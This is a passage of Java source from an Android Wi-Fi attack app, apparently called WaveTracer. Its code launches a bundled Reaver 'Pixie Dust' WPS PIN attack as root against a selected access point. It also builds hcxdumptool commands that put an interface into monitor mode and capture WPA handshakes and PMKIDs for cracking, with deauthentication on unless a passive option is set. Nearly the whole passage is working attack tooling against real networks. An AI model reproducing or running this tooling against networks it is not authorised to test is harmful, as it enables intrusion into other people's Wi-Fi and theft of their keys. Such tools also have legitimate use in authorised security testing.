        row.setPadding(dp(10), dp(10), dp(10), dp(10));
        row.setBackground(roundedBackground(Color.WHITE, Color.rgb(216, 224, 234), 8));
        row.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                showWpsNetworkDialog(record);
            }
        });

        LinearLayout signalGroup = new LinearLayout(this);
        signalGroup.setOrientation(LinearLayout.VERTICAL);
        signalGroup.setGravity(Gravity.CENTER);
        WifiSignalIcon signalIcon = new WifiSignalIcon(this, record.signalValue());
        signalGroup.addView(signalIcon, new LinearLayout.LayoutParams(dp(34), dp(30)));
        row.addView(signalGroup, new LinearLayout.LayoutParams(dp(48), LinearLayout.LayoutParams.WRAP_CONTENT));

        LinearLayout textGroup = new LinearLayout(this);
        textGroup.setOrientation(LinearLayout.VERTICAL);
        TextView essid = new TextView(this);
        essid.setText(record.displayName());
        essid.setTextSize(16);
        essid.setTextColor(Color.rgb(22, 28, 38));
        essid.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        essid.setMaxLines(2);
        textGroup.addView(essid, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        textGroup.addView(body(record.manufacturer.length() == 0 ? "Manufacturer: NA" : record.manufacturer), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        row.addView(textGroup, new LinearLayout.LayoutParams(
                0,
                LinearLayout.LayoutParams.WRAP_CONTENT,
                1));

        if (record.hasWps()) {
            int bg = record.isWpsV1() ? Color.rgb(255, 238, 209) : Color.rgb(219, 246, 235);
            int fg = record.isWpsV1() ? Color.rgb(151, 83, 18) : Color.rgb(19, 104, 72);
            row.addView(captureTag("WPS " + record.wpsVersion, bg, fg), new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.WRAP_CONTENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT));
        }
        return row;
    }

    private void showWpsNetworkDialog(WpsNetworkRecord record) {
        LinearLayout panel = new LinearLayout(this);
        panel.setOrientation(LinearLayout.VERTICAL);
        panel.setPadding(dp(4), dp(4), dp(4), 0);

        panel.addView(body("BSSID: " + record.bssid), fullWidth(4));
        panel.addView(body("Canal: " + valueOrDefault(record.channel, "NA")), fullWidth(4));
        panel.addView(body("WPS: " + (record.hasWps() ? record.wpsVersion : "no detectado")), fullWidth(4));
        panel.addView(body("Manufacturer: " + valueOrDefault(record.manufacturer, "NA")), fullWidth(record.hasWps() ? 14 : 0));

        if (record.hasWps()) {
            Button pixieButton = primaryButton("Probar Pixie Dust");
            pixieButton.setOnClickListener(new View.OnClickListener() {
                @Override
                public void onClick(View view) {
                    startPixieDustAttack(record);
                }
            });
            panel.addView(pixieButton, fullWidth(0));
        }

        new AlertDialog.Builder(this)
                .setTitle(record.displayName())
                .setView(panel)
                .setPositiveButton("Cerrar", null)
                .show();
    }

    private void startPixieDustAttack(final WpsNetworkRecord record) {
        final File reaver = ensureBundledTool("reaver");
        if (reaver == null) {
            Toast.makeText(this, "No se pudo extraer Reaver integrado.", Toast.LENGTH_LONG).show();
            return;
        }
        final String iface = value(wpsInterfaceInput, getSavedWpsInterface()).trim();
        if (!isSafeInterfaceName(iface)) {
            Toast.makeText(this, "Interfaz WPS invalida.", Toast.LENGTH_LONG).show();
            return;
        }

        LinearLayout panel = new LinearLayout(this);
        panel.setOrientation(LinearLayout.VERTICAL);
        panel.setPadding(dp(4), dp(4), dp(4), 0);

        TextView meta = body(record.bssid + "  canal " + valueOrDefault(record.channel, "NA") + "  " + iface);
        panel.addView(meta, fullWidth(8));

        final ScrollView consoleScroll = new ScrollView(this);
        final TextView console = new TextView(this);
        console.setTextSize(12);
        console.setTypeface(Typeface.MONOSPACE);
        console.setTextColor(Color.rgb(226, 232, 240));
        console.setPadding(dp(10), dp(10), dp(10), dp(10));
        console.setBackgroundColor(Color.rgb(15, 20, 28));
        consoleScroll.addView(console, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT,
                ScrollView.LayoutParams.WRAP_CONTENT));
        panel.addView(consoleScroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                dp(360)));

        final AlertDialog dialog = new AlertDialog.Builder(this)
                .setTitle(record.displayName())
                .setView(panel)
                .setNegativeButton("Cancelar", null)
                .create();
        dialog.setCanceledOnTouchOutside(false);
        dialog.setOnShowListener(new android.content.DialogInterface.OnShowListener() {
            @Override
            public void onShow(android.content.DialogInterface ignored) {
                final Button cancel = dialog.getButton(AlertDialog.BUTTON_NEGATIVE);
                cancel.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View view) {
                        stopReaverFor(record);
                        appendConsole(console, consoleScroll, "\nWaveTracer: cancelado por el usuario.\n");
                        cancel.setText("Cerrar");
                        cancel.setOnClickListener(new View.OnClickListener() {
                            @Override
                            public void onClick(View view) {
                                dialog.dismiss();
                            }
                        });
                    }
                });
                runPixieDustAttack(record, reaver, iface, console, consoleScroll, cancel, dialog);
            }
        });
        dialog.show();
    }

    private void runPixieDustAttack(final WpsNetworkRecord record, final File reaver, final String iface,
                                   final TextView console, final ScrollView consoleScroll, final Button cancelButton,
                                   final AlertDialog dialog) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                appendConsole(console, consoleScroll, "WaveTracer Pixie Dust\n");
                appendConsole(console, consoleScroll, "Target: " + record.displayName() + " (" + record.bssid + ")\n");
                appendConsole(console, consoleScroll, "Interface: " + iface + "\n\n");

                if (!reaverSupportsPixie(reaver)) {
                    appendConsole(console, consoleScroll,
                            "Este binario Reaver integrado no expone -K/--pixie-dust.\n" +
                            "No lanzo un ataque normal porque no seria Pixie Dust.\n");
                    markConsoleFinished(cancelButton, dialog);
                    return;
                }

                int timeout = parsePositiveInt(getSavedPixieTimeout(), 60);
                String command = buildPixieDustCommand(reaver, iface, record);
                appendConsole(console, consoleScroll, "$ reaver -i " + iface + " -b " + record.bssid + " -K -N -S -v\n\n");
                StreamResult result = runRootCommandStream(command, timeout, record, console, consoleScroll);
                appendConsole(console, consoleScroll, "\nWaveTracer: Reaver exit code " + result.exitCode + "\n");
                markConsoleFinished(cancelButton, dialog);
            }
        }).start();
    }

    private boolean reaverSupportsPixie(File reaver) {
        CommandResult result = runRootCommandCapture(androidToolEnvPrefix() + shellQuote(reaver.getAbsolutePath()) + " --help 2>&1", 10);
        String help = result.output.toLowerCase(Locale.US);
        return help.contains("pixie") || help.contains("--pixie-dust") || help.contains("-k,");
    }

    private String buildPixieDustCommand(File reaver, String iface, WpsNetworkRecord record) {
        File confDir = new File(getFilesDir(), "reaver");
        if (!confDir.exists()) {
            confDir.mkdirs();
        }
        StringBuilder command = new StringBuilder();
        command.append("cd ").append(shellQuote(confDir.getAbsolutePath())).append(" && ");
        command.append(androidToolEnvPrefix());
        command.append(shellQuote(reaver.getAbsolutePath()));
        command.append(" -i ").append(shellQuote(iface));
        command.append(" -b ").append(shellQuote(record.bssid));
        if (record.channel.matches("[0-9]{1,3}")) {
            command.append(" -c ").append(shellQuote(record.channel));
        }
        if (record.essid.length() > 0 && !record.essid.startsWith("hidden_")) {
            command.append(" -e ").append(shellQuote(record.essid));
        }
        command.append(" -K -N -S -v");
        command.append(" 2>&1");
        return command.toString();
    }

    private String androidToolEnvPrefix() {
        return "export LD_LIBRARY_PATH=/system/lib64:/vendor/lib64:/system_ext/lib64:${LD_LIBRARY_PATH}; ";
    }

    private StreamResult runRootCommandStream(String command, int timeoutSeconds, WpsNetworkRecord record,
                                              final TextView console, final ScrollView consoleScroll) {
        Process process = null;
        BufferedReader reader = null;
        long deadline = System.currentTimeMillis() + Math.max(5, timeoutSeconds) * 1000L;
        try {
            process = new ProcessBuilder("su", "-c", command)
                    .redirectErrorStream(true)
                    .start();
            reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
            while (true) {
                while (reader.ready()) {
                    String line = reader.readLine();
                    if (line == null) {
                        break;
                    }
                    appendConsole(console, consoleScroll, line + "\n");
                }
                try {
                    int exitCode = process.exitValue();
                    String line;
                    while ((line = reader.readLine()) != null) {
                        appendConsole(console, consoleScroll, line + "\n");
                    }
                    return new StreamResult(exitCode);
                } catch (IllegalThreadStateException stillRunning) {
                    if (System.currentTimeMillis() > deadline) {
                        appendConsole(console, consoleScroll, "\nWaveTracer: timeout alcanzado.\n");
                        process.destroy();
                        stopReaverFor(record);
                        return new StreamResult(124);
                    }
                    try {
                        Thread.sleep(140);
                    } catch (InterruptedException interrupted) {
                        process.destroy();
                        stopReaverFor(record);
                        Thread.currentThread().interrupt();
                        return new StreamResult(130);
                    }
                }
            }
        } catch (IOException exception) {
            appendConsole(console, consoleScroll, "WaveTracer: " + exception.getMessage() + "\n");
            return new StreamResult(-1);
        } finally {
            if (reader != null) {
                try {
                    reader.close();
                } catch (IOException ignored) {
                }
            }
            if (process != null) {
                process.destroy();
            }
        }
    }

    private void stopReaverFor(WpsNetworkRecord record) {
        String safeBssid = record.bssid.replaceAll("[^0-9A-Fa-f:]", "");
        if (safeBssid.length() == 0) {
            runRootCommandCapture("pkill -f '[r]eaver' 2>/dev/null || true", 5);
            return;
        }
        runRootCommandCapture("pkill -f " + shellQuote("[r]eaver.*" + safeBssid) + " 2>/dev/null || true", 5);
    }

    private void appendConsole(final TextView console, final ScrollView scroll, final String text) {
        uiHandler.post(new Runnable() {
            @Override
            public void run() {
                console.append(text);
                scroll.post(new Runnable() {
                    @Override
                    public void run() {
                        scroll.fullScroll(View.FOCUS_DOWN);
                    }
                });
            }
        });
    }

    private void markConsoleFinished(final Button button, final AlertDialog dialog) {
        uiHandler.post(new Runnable() {
            @Override
            public void run() {
                button.setText("Cerrar");
                button.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View view) {
                        dialog.dismiss();
                    }
                });
            }
        });
    }

    private void scheduleCaptureRefreshes() {
        if (captureResultsList == null) {
            return;
        }
        Handler handler = new Handler(Looper.getMainLooper());
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                loadSyncedCaptures();
            }
        }, 1500);
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                loadSyncedCaptures();
            }
        }, 5000);
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                loadSyncedCaptures();
            }
        }, 15000);
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                loadSyncedCaptures();
            }
        }, 30000);
    }

    private void scheduleLiveCaptureRefreshes() {
        if (liveCapturePolling) {
            return;
        }
        liveCapturePolling = true;
        uiHandler.post(new Runnable() {
            @Override
            public void run() {
                liveCapturePolling = false;
                LiveCaptureState state = readLiveCaptureState();
                renderLiveCaptureState(state);
                if (selectedTab == 0 || state.running) {
                    scheduleLiveCaptureRefreshesDelayed();
                }
            }
        });
    }

    private void scheduleLiveCaptureRefreshesDelayed() {
        uiHandler.postDelayed(new Runnable() {
            @Override
            public void run() {
                scheduleLiveCaptureRefreshes();
            }
        }, 2000);
    }

    private LiveCaptureState readLiveCaptureState() {
        LiveCaptureState state = new LiveCaptureState();
        File stateDir = getStateMirrorDir();
        if (stateDir == null) {
            return state;
        }

        File statusFile = new File(stateDir, "status.properties");
        Map<String, String> status = readSimpleProperties(statusFile);
        state.running = "1".equals(status.get("running"));
        state.session = valueOrDefault(status.get("session"), "");
        state.updated = valueOrDefault(status.get("updated_text"), "");
        if (state.running && isLiveStateStale(statusFile, 60000)) {
            state.running = isHcxdumptoolRunning();
        }

        File csvFile = new File(stateDir, "live.csv");
        BufferedReader reader = null;
        try {
            if (csvFile.exists()) {
                reader = new BufferedReader(new FileReader(csvFile));
                String line;
                boolean first = true;
                Map<String, Integer> indexes = new LinkedHashMap<String, Integer>();
                while ((line = reader.readLine()) != null) {
                    if (first) {
                        first = false;
                        String[] header = parseCsvLine(line);
                        for (int i = 0; i < header.length; i++) {
                            indexes.put(header[i].trim().toLowerCase(Locale.US), Integer.valueOf(i));
                        }
                        continue;
                    }
                    String[] values = parseCsvLine(line);
                    String bssid = csvValue(values, indexes, "bssid", 0);
                    if (bssid.length() == 0) {
                        continue;
                    }
                    LiveNetworkRecord record = new LiveNetworkRecord(
                            bssid,
                            csvValue(values, indexes, "essid", 1),
                            csvValue(values, indexes, "channel", 2),
                            csvValue(values, indexes, "last_seen", 3),
                            "1".equals(csvValue(values, indexes, "handshake", 4)),
                            "1".equals(csvValue(values, indexes, "pmkid", 5)),
                            csvValue(values, indexes, "flags", 6));
                    state.networks.put(record.bssid, record);
                }
            }
        } catch (IOException ignored) {
        } finally {
            if (reader != null) {
                try {
                    reader.close();
                } catch (IOException ignored) {
                }
            }
        }
        return state;
    }

    private void renderLiveCaptureState(LiveCaptureState state) {
        boolean running = state != null && state.running;
        if (captureStatusDot != null) {
            captureStatusDot.setRunning(running);
            captureStatusDot.setContentDescription(running ? "Capture running" : "Capture stopped");
        }
        if (captureIdlePanel != null) {
            captureIdlePanel.setVisibility(running ? View.GONE : View.VISIBLE);
        }
        if (captureActivePanel != null) {
            captureActivePanel.setVisibility(running ? View.VISIBLE : View.GONE);
        }
        if (!running || state == null) {
            return;
        }

        int handshakes = 0;
        int pmkids = 0;
        int unique = 0;
        for (LiveNetworkRecord record : state.networks.values()) {
            if (record.handshake) {
                handshakes++;
            }
            if (record.pmkid) {
                pmkids++;
            }
            if (record.handshake || record.pmkid) {
                unique++;
            }
        }
        if (liveHandshakeCounterView != null) {
            liveHandshakeCounterView.setText("Handshakes capturados: " + handshakes);
        }
        if (livePmkidCounterView != null) {
            livePmkidCounterView.setText("Numero de pmkids capturados: " + pmkids);
        }
        if (liveUniqueCounterView != null) {
            liveUniqueCounterView.setText("Hashes unicos: " + unique);
        }
        if (liveCaptureStatusView != null) {
            String status = state.networks.size() + " redes detectadas";
            if (state.updated.length() > 0) {
                status += " - " + state.updated;
            }
            liveCaptureStatusView.setText(status);
        }
        renderLiveNetworkList(state);
    }

    private void renderLiveNetworkList(LiveCaptureState state) {
        if (liveCaptureResultsList == null) {
            return;
        }
        liveCaptureResultsList.removeAllViews();
        if (state.networks.size() == 0) {
            liveCaptureResultsList.addView(captureMessage("Esperando redes detectadas por hcxdumptool."), fullWidth(0));
            return;
        }
        for (LiveNetworkRecord record : state.networks.values()) {
            LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            params.setMargins(0, 0, 0, dp(8));
            liveCaptureResultsList.addView(liveNetworkRow(record), params);
        }
    }

    private View liveNetworkRow(final LiveNetworkRecord record) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(12), dp(10), dp(10), dp(10));
        row.setBackground(roundedBackground(Color.WHITE, Color.rgb(216, 224, 234), 8));
        row.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                showLiveNetworkDialog(record);
            }
        });

        LinearLayout textGroup = new LinearLayout(this);
        textGroup.setOrientation(LinearLayout.VERTICAL);
        TextView essid = new TextView(this);
        essid.setText(record.displayName());
        essid.setTextSize(16);
        essid.setTextColor(Color.rgb(22, 28, 38));
        essid.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        essid.setMaxLines(2);
        textGroup.addView(essid, fullWidth(2));
        textGroup.addView(body("Canal " + valueOrDefault(record.channel, "NA") + " - " + record.lastSeen), fullWidth(0));
        row.addView(textGroup, new LinearLayout.LayoutParams(
                0,
                LinearLayout.LayoutParams.WRAP_CONTENT,
                1));

        LinearLayout tags = new LinearLayout(this);
        tags.setOrientation(LinearLayout.HORIZONTAL);
        if (record.handshake) {
            tags.addView(captureTag("HS", Color.rgb(226, 237, 255), Color.rgb(31, 78, 151)));
        }
        if (record.pmkid) {
            LinearLayout.LayoutParams pmParams = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.WRAP_CONTENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            pmParams.setMargins(dp(6), 0, 0, 0);
            tags.addView(captureTag("PM", Color.rgb(255, 244, 204), Color.rgb(140, 92, 0)), pmParams);
        }
        row.addView(tags, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        return row;
    }

    private void showLiveNetworkDialog(LiveNetworkRecord record) {
        StringBuilder message = new StringBuilder();
        message.append("BSSID: ").append(record.bssid).append('\n');
        message.append("Canal: ").append(valueOrDefault(record.channel, "NA")).append('\n');
        message.append("Ultima vez: ").append(valueOrDefault(record.lastSeen, "NA")).append('\n');
        message.append("Handshake: ").append(record.handshake ? "si" : "no").append('\n');
        message.append("PMKID: ").append(record.pmkid ? "si" : "no").append('\n');
        if (record.flags.length() > 0) {
            message.append("Flags: ").append(record.flags);
        }
        new AlertDialog.Builder(this)
                .setTitle(record.displayName())
                .setMessage(message.toString())
                .setPositiveButton("Cerrar", null)
                .show();
    }

    private String buildCaptureCommand(boolean showErrors) {
        String iface = value(interfaceInput, getSavedCaptureInterface()).trim();
        if (iface.length() == 0) {
            return validationError(showErrors, "Indica una interfaz.");
        }

        String sessionName = "session_" + new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date());
        String appMirrorPath = getAppMirrorChrootPath();
        int syncMode = prepareSyncScript(appMirrorPath);
        if (syncMode < 0) {
            return validationError(showErrors, "No se pudo preparar sync.sh.");
        }
        int liveMode = prepareLiveCaptureScript();
        if (liveMode < 0) {
            return validationError(showErrors, "No se pudo preparar live_capture.py.");
        }

        StringBuilder command = new StringBuilder();
        commandLine(command, "clear");
        command.append(buildSyncScriptInstallCommand(appMirrorPath, syncMode));
        command.append(buildLiveScriptInstallCommand(appMirrorPath, liveMode));
        commandLine(command, "mkdir -p " + shellQuote(TMP_DIR) + " " + shellQuote(CAPTURE_DIR));
        commandLine(command, "APP_MIRROR=" + shellQuote(appMirrorPath));
        commandLine(command, "STATE=" + shellQuote(STATE_DIR));
        commandLine(command, "mkdir -p \"$STATE\" \"$APP_MIRROR/state\"");
        commandLine(command, "SESSION=" + shellQuote(TMP_DIR + "/" + sessionName));
        commandLine(command, "mkdir -p \"${SESSION}\"");
        commandLine(command, "BASE=\"${SESSION}/capture\"");
        commandLine(command, "rm -f \"$STATE/live.csv\" \"$APP_MIRROR/state/live.csv\"");
        commandLine(command, "printf 'running=1\\nsession=%s\\nupdated=%s\\nupdated_text=%s\\n' \"$SESSION\" \"$(date +%s)\" \"$(date '+%Y-%m-%d %H:%M:%S')\" > \"$STATE/status.properties\"");
        commandLine(command, "cp \"$STATE/status.properties\" \"$APP_MIRROR/state/status.properties\" 2>/dev/null || true");
        commandLine(command, "DUMP_ARGS=''");
        if (passiveCheck.isChecked()) {
            appendOptionalHcxdumpArg(command, "--disable_deauthentication", "--disable_deauthentication");
            appendOptionalHcxdumpArg(command, "--disable_proberequest", "--disable_proberequest");
            appendOptionalHcxdumpArg(command, "--disable_association", "--disable_association");
            appendOptionalHcxdumpArg(command, "--disable_reassociation", "--disable_reassociation");
            appendOptionalHcxdumpArg(command, "--disable_beacon", "--disable_beacon");
            appendOptionalHcxdumpArg(command, "--attemptclientmax=", "--attemptclientmax=0");
            appendOptionalHcxdumpArg(command, "--attemptapmax=", "--attemptapmax=0");
        }
        appendOptionalHcxdumpArg(command, "--rds=", "--rds=3");
        appendOptionalHcxdumpArg(command, "--rdt", "--rdt");
        commandLine(command, "echo 'WaveTracer: setting monitor mode on " + shellSafeEcho(iface) + "'");
        commandLine(command, "hcxdumptool -m " + shellQuote(iface));
        commandLine(command, "sleep 1");

        String hcxCapture = "hcxdumptool -i " + shellQuote(iface) + " -w \"${BASE}.pcapng\" $DUMP_ARGS";
        commandLine(command, "export WT_STATE=\"$STATE\" WT_MIRROR=\"$APP_MIRROR/state\" WT_SESSION=\"$SESSION\" WT_PCAPNG=\"${BASE}.pcapng\" WT_CAPTURE_CSV=\"${BASE}.csv\"");
        if (gpsdCheck.isChecked()) {
            commandLine(command, "GPS_ARGS=''");
            commandLine(command, "if [ -S /run/gpsd.sock ] || [ -S /var/run/gpsd.sock ] || pidof gpsd >/dev/null 2>&1 || pgrep -x gpsd >/dev/null 2>&1; then");
            commandLine(command, "  hcxdumptool -h 2>&1 | grep -q -- '--gpsd' && GPS_ARGS=\"$GPS_ARGS --gpsd\"");
            commandLine(command, "  hcxdumptool -h 2>&1 | grep -q -- '--nmea_out' && GPS_ARGS=\"$GPS_ARGS --nmea_out=${SESSION}/gps.nmea\"");
            commandLine(command, "  hcxdumptool -h 2>&1 | grep -q -- '--nmea_pcapng' && GPS_ARGS=\"$GPS_ARGS --nmea_pcapng\"");
            commandLine(command, "else");
            commandLine(command, "  echo 'WaveTracer: GPSD not available, starting capture without GPS'");
            commandLine(command, "fi");
            commandLine(command, "if command -v python3 >/dev/null 2>&1 && [ -f " + shellQuote(LIVE_CAPTURE_SCRIPT) + " ]; then");
            commandLine(command, "  python3 -u " + shellQuote(LIVE_CAPTURE_SCRIPT) + " --watch > \"${SESSION}/live.log\" 2>&1 & LIVE_PID=$!");
            commandLine(command, "fi");
            commandLine(command, hcxCapture + " $GPS_ARGS");
        } else {
            commandLine(command, "if command -v python3 >/dev/null 2>&1 && [ -f " + shellQuote(LIVE_CAPTURE_SCRIPT) + " ]; then");
            commandLine(command, "  python3 -u " + shellQuote(LIVE_CAPTURE_SCRIPT) + " --watch > \"${SESSION}/live.log\" 2>&1 & LIVE_PID=$!");
            commandLine(command, "fi");
            commandLine(command, hcxCapture);
        }
        commandLine(command, "RC=$?");
        commandLine(command, "if [ -n \"${LIVE_PID:-}\" ]; then kill \"$LIVE_PID\" 2>/dev/null || true; wait \"$LIVE_PID\" 2>/dev/null || true; fi");
        commandLine(command, "if command -v python3 >/dev/null 2>&1 && [ -f " + shellQuote(LIVE_CAPTURE_SCRIPT) + " ]; then python3 -u " + shellQuote(LIVE_CAPTURE_SCRIPT) + " --scan-once >/dev/null 2>&1 || true; fi");
        commandLine(command, "printf 'running=0\\nsession=%s\\nupdated=%s\\nupdated_text=%s\\n' \"$SESSION\" \"$(date +%s)\" \"$(date '+%Y-%m-%d %H:%M:%S')\" > \"$STATE/status.properties\"");
        commandLine(command, "cp \"$STATE/status.properties\" \"$APP_MIRROR/state/status.properties\" 2>/dev/null || true");
        commandLine(command, "echo");
        commandLine(command, "echo \"WaveTracer session: ${SESSION}\"");
        commandLine(command, "echo \"hcxdumptool exit code: $RC\"");
        commandLine(command, "/bin/sh " + shellQuote(SYNC_SCRIPT));
        commandLine(command, "echo \"WaveTracer sync finished\"");
        return oneLineShell(command.toString());
    }

    private String buildStopCaptureCommand(boolean showErrors) {
        String appMirrorPath = getAppMirrorChrootPath();
        int syncMode = prepareSyncScript(appMirrorPath);
        if (syncMode < 0) {
            return validationError(showErrors, "No se pudo preparar sync.sh.");
        }
        StringBuilder command = new StringBuilder();
        commandLine(command, "clear");
        command.append(buildSyncScriptInstallCommand(appMirrorPath, syncMode));
        commandLine(command, "APP_MIRROR=" + shellQuote(appMirrorPath));
        commandLine(command, "STATE=" + shellQuote(STATE_DIR));
        commandLine(command, "mkdir -p \"$STATE\" \"$APP_MIRROR/state\"");
        commandLine(command, "echo 'WaveTracer: stopping hcxdumptool'");
        commandLine(command, "pkill -f '[h]cxdumptool' 2>/dev/null || true");
        commandLine(command, "pkill -f '[l]ive_capture.py' 2>/dev/null || true");
        commandLine(command, "printf 'running=0\\nsession=stopped\\nupdated=%s\\nupdated_text=%s\\n' \"$(date +%s)\" \"$(date '+%Y-%m-%d %H:%M:%S')\" > \"$STATE/status.properties\"");
        commandLine(command, "cp \"$STATE/status.properties\" \"$APP_MIRROR/state/status.properties\" 2>/dev/null || true");
        commandLine(command, "/bin/sh " + shellQuote(SYNC_SCRIPT));
        commandLine(command, "echo 'WaveTracer stopped'");
        return oneLineShell(command.toString());
    }

    private void appendOptionalHcxdumpArg(StringBuilder command, String helpPattern, String argument) {
        commandLine(command, "hcxdumptool -h 2>&1 | grep -q -- " + shellQuote(helpPattern) + " && DUMP_ARGS=\"$DUMP_ARGS " + argument + "\"");
    }

    private String buildWpsScanCommand(boolean showErrors) {
        String iface = value(wpsInterfaceInput, getSavedWpsInterface()).trim();
        if (iface.length() == 0) {
            return validationError(showErrors, "Indica la interfaz WPS en Ajustes.");
        }
        String appMirrorPath = getAppMirrorChrootPath();
        int scriptMode = prepareWpsScanScript();
        if (scriptMode < 0) {
            return validationError(showErrors, "No se pudo preparar wps_scan.py.");
        }
        StringBuilder command = new StringBuilder();
        commandLine(command, "clear");
        command.append(buildWpsScanScriptInstallCommand(appMirrorPath, scriptMode));
        commandLine(command, "mkdir -p " + shellQuote(STATE_DIR) + " " + shellQuote(appMirrorPath + "/state"));
        commandLine(command, "export WT_WPS_IFACE=" + shellQuote(iface) + " WT_WPS_STATE=" + shellQuote(STATE_DIR) + " WT_WPS_MIRROR=" + shellQuote(appMirrorPath + "/state"));
        commandLine(command, "python3 -u " + shellQuote(WPS_SCAN_SCRIPT));
        commandLine(command, "echo 'WaveTracer WPS scan finished'");
        return oneLineShell(command.toString());
    }

    private String buildSyncCommand(boolean showErrors) {
        String appMirrorPath = getAppMirrorChrootPath();
        int syncMode = prepareSyncScript(appMirrorPath);
        if (syncMode < 0) {
            return validationError(showErrors, "No se pudo preparar sync.sh.");
        }
        if (syncMode > 0) {
            return joinShellCommands(
                    "clear",
                    "/bin/sh " + shellQuote(SYNC_SCRIPT));
        }
        return joinShellCommands(
                "clear",
                "mkdir -p " + shellQuote(WAVETRACER_ROOT) + " " + shellQuote(TMP_DIR) + " " + shellQuote(CAPTURE_DIR),
                "rm -f " + shellQuote(SYNC_SCRIPT),
                "cat " + shellQuote(appMirrorPath + "/sync.sh") + " > " + shellQuote(SYNC_SCRIPT) + " && chmod +x " + shellQuote(SYNC_SCRIPT) + " && /bin/sh " + shellQuote(SYNC_SCRIPT) + " || echo 'WaveTracer: no se pudo actualizar sync.sh'");
    }

    private String buildInstallDependenciesCommand(boolean showErrors) {
        String appMirrorPath = getAppMirrorChrootPath();
        int syncMode = prepareSyncScript(appMirrorPath);
        if (syncMode < 0) {
            return validationError(showErrors, "No se pudo preparar sync.sh.");
        }
        String installSync = syncMode > 0
                ? "chmod +x " + shellQuote(SYNC_SCRIPT)
                : "rm -f " + shellQuote(SYNC_SCRIPT) + "; cat " + shellQuote(appMirrorPath + "/sync.sh") + " > " + shellQuote(SYNC_SCRIPT) + "; chmod +x " + shellQuote(SYNC_SCRIPT);
        return joinShellCommands(
                "clear",
                "export DEBIAN_FRONTEND=noninteractive",
                "apt-get update",
                "apt-get install -y --no-install-recommends hcxdumptool hcxtools iw wireless-tools gpsd gpsd-clients tshark gawk coreutils findutils grep sed curl ca-certificates python3",
                "mkdir -p " + shellQuote(TMP_DIR) + " " + shellQuote(CAPTURE_DIR),
                "command -v hcxdumptool hcxpcapngtool hcxhashtool hcxhash2cap iw tshark editcap mergecap python3",
                "mkdir -p " + shellQuote(WAVETRACER_ROOT) + " " + shellQuote(TMP_DIR) + " " + shellQuote(CAPTURE_DIR),
                installSync,
                "echo 'WaveTracer dependencies ready.'");
    }

    private String buildSyncScriptInstallCommand(String appMirrorPath, int syncMode) {
        if (syncMode > 0) {
            return "";
        }
        StringBuilder command = new StringBuilder();
        commandLine(command, "mkdir -p " + shellQuote(WAVETRACER_ROOT) + " " + shellQuote(TMP_DIR) + " " + shellQuote(CAPTURE_DIR));
        commandLine(command, "rm -f " + shellQuote(SYNC_SCRIPT));
        commandLine(command, "cat " + shellQuote(appMirrorPath + "/sync.sh") + " > " + shellQuote(SYNC_SCRIPT));
        commandLine(command, "chmod +x " + shellQuote(SYNC_SCRIPT));
        return command.toString();
    }

    private String buildLiveScriptInstallCommand(String appMirrorPath, int liveMode) {
        if (liveMode > 0) {
            return "";
        }
        StringBuilder command = new StringBuilder();
        commandLine(command, "mkdir -p " + shellQuote(WAVETRACER_ROOT) + " " + shellQuote(STATE_DIR));
        commandLine(command, "rm -f " + shellQuote(LIVE_CAPTURE_SCRIPT));
        commandLine(command, "cat " + shellQuote(appMirrorPath + "/live_capture.py") + " > " + shellQuote(LIVE_CAPTURE_SCRIPT));
        commandLine(command, "chmod +x " + shellQuote(LIVE_CAPTURE_SCRIPT));
        return command.toString();
    }

    private String buildWpsScanScriptInstallCommand(String appMirrorPath, int scriptMode) {
        if (scriptMode > 0) {
            return "";
        }
        StringBuilder command = new StringBuilder();
        commandLine(command, "mkdir -p " + shellQuote(WAVETRACER_ROOT) + " " + shellQuote(STATE_DIR));
        commandLine(command, "rm -f " + shellQuote(WPS_SCAN_SCRIPT));
        commandLine(command, "cat " + shellQuote(appMirrorPath + "/wps_scan.py") + " > " + shellQuote(WPS_SCAN_SCRIPT));
        commandLine(command, "chmod +x " + shellQuote(WPS_SCAN_SCRIPT));
        return command.toString();
    }

    private int prepareSyncScript(String appMirrorPath) {
        if (!writeSharedSyncScript(appMirrorPath)) {
            return -1;
        }
        return installSyncScriptIntoChroot() ? 1 : 0;
    }

    private int prepareLiveCaptureScript() {
        if (!writeSharedLiveCaptureScript()) {
            return -1;
        }
        return installLiveCaptureScriptIntoChroot() ? 1 : 0;
    }

    private int prepareWpsScanScript() {
        if (!writeSharedWpsScanScript()) {
            return -1;
        }
        return installWpsScanScriptIntoChroot() ? 1 : 0;
    }

    private boolean writeSharedSyncScript(String appMirrorPath) {
        File sharedDir = getSharedWaveTracerDir();
        if (sharedDir == null) {
            return false;
        }
        File script = new File(sharedDir, "sync.sh");
        FileWriter writer = null;
        try {
            writer = new FileWriter(script, false);
